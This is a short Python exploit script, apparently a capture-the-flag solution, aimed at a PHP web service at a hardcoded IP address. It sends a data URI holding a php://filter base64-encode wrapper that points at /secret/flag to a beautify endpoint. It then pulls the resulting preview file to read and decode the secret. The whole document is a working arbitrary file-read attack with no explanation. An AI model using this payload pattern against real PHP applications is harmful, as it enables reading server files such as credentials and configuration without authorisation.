import base64
import requests

BASE = "http://39.105.213.28:49102"

line = "php://filter/read=convert.base64-encode/resource=/secret/flag"
payload = {
    "data": "data:text/plain;base64," + base64.b64encode(line.encode()).decode(),
    "preview_type": "data_uri",
}

r = requests.post(f"{BASE}/api/beautify.php", json=payload, timeout=10)
r.raise_for_status()
obj = r.json()

preview_file = obj["preview_file"]
flag_b64 = requests.get(f"{BASE}/api/preview.php", params={"file": preview_file}, timeout=10).text.strip()
flag = base64.b64decode(flag_b64).decode().strip()

print(flag_b64)
print(flag)